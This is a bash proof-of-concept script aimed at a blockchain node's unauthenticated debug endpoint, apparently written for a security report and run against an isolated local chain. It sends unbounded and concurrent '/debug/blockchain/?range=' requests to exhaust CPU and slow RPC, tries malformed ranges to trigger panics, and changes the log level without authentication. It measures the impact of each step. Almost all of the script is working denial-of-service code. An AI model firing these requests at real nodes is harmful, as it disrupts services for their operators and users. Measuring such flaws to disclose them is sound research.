#!/usr/bin/env bash
# Unauthenticated debug endpoint: unbounded loop in /debug/blockchain/ (core/block/blockchain.go Draw).
# Isolated local chain. Measures request cost and impact on RPC latency / node CPU.
set -u
export LD_LIBRARY_PATH="$PWD/vm/v8vm/v8/libv8/_linux_amd64"
sep() { echo; echo "===== $* ====="; }
cpu() { awk '{print $14+$15}' /proc/$(cat /tmp/node.pid)/stat 2>/dev/null; }
rpc_lat() { /usr/bin/env python3 - <<'PY'
import time,urllib.request
s=time.time()
try:
    urllib.request.urlopen(urllib.request.Request("http://127.0.0.1:30001/getChainInfo",data=b"{}",method="POST"),timeout=10).read()
    print(f"{(time.time()-s)*1000:.0f}ms")
except Exception as e:
    print(f"ERR {type(e).__name__}")
PY
}

sep "node"
if ! curl -s -m 3 -X POST 127.0.0.1:30001/getChainInfo -d '{}' | grep -q head_block; then
  echo "node not running - booting"; (./bin/iserver -f /tmp/iserver.yml >> dos.log 2>&1 & echo $! > /tmp/node.pid)
  for _ in $(seq 1 60); do curl -s -m 2 -X POST 127.0.0.1:30001/getChainInfo -d '{}' | grep -q head_block && break; sleep 2; done
fi
echo "head=$(curl -s -m 5 -X POST 127.0.0.1:30001/getChainInfo -d '{}' | head -c 120)"

sep "baseline rpc latency (5 samples)"
for _ in 1 2 3 4 5; do echo "  $(rpc_lat)"; done

sep "single request: /debug/blockchain/?range=1-10000000 (30s cap)"
C0=$(cpu); S0=$(date +%s)
curl -s -m 30 "http://127.0.0.1:30003/debug/blockchain/?range=1-10000000" -o /tmp/draw1.out -w "http_code=%{http_code} bytes=%{size_download} time=%{time_total}\n" || echo "curl exit=$? (timeout expected)"
C1=$(cpu); S1=$(date +%s)
echo "cpu_ticks_used=$((C1-C0)) wall=$((S1-S0))s output_bytes=$(wc -c < /tmp/draw1.out)"

sep "range with missing dash (panic surface)"
curl -s -m 5 "http://127.0.0.1:30003/debug/blockchain/?range=7" -o /dev/null -w "http_code=%{http_code} time=%{time_total}\n"
curl -s -m 5 "http://127.0.0.1:30003/debug/blockchain/?range=999999-1" -o /dev/null -w "http_code=%{http_code} time=%{time_total}\n"
echo "node alive after: $(curl -s -m 3 -X POST 127.0.0.1:30001/getChainInfo -d '{}' | grep -o head_block | head -1)"

sep "4 concurrent unbounded requests vs rpc latency"
for i in 1 2 3 4; do curl -s -m 25 "http://127.0.0.1:30003/debug/blockchain/?range=1-9223372036854775807" -o /dev/null & done
sleep 3
C0=$(cpu)
for _ in 1 2 3 4 5 6; do echo "  rpc $(rpc_lat)"; done
sleep 5; C1=$(cpu); echo "cpu_ticks_used_5s=$((C1-C0)) (100 ticks = 1 core-second)"
pkill -f "debug/blockchain" 2>/dev/null; sleep 1
echo "rpc after release: $(rpc_lat)  $(rpc_lat)  $(rpc_lat)"

sep "setloglevel unauthenticated"
curl -s -m 5 "http://127.0.0.1:30003/debug/setloglevel/?level=debug" -w " http_code=%{http_code}\n"
curl -s -m 5 "http://127.0.0.1:30003/debug/setloglevel/?level=debug" -w " http_code=%{http_code}\n"
echo "log size before/after 2 calls recorded below"
ls -l dos.log | awk '{print "dos.log bytes:",$5}'
curl -s -m 5 "http://127.0.0.1:30003/debug/setloglevel/?level=error" -o /dev/null
echo "restored level=error"

sep "node still alive"
curl -s -m 5 -X POST 127.0.0.1:30001/getChainInfo -d '{}' | head -c 200; echo
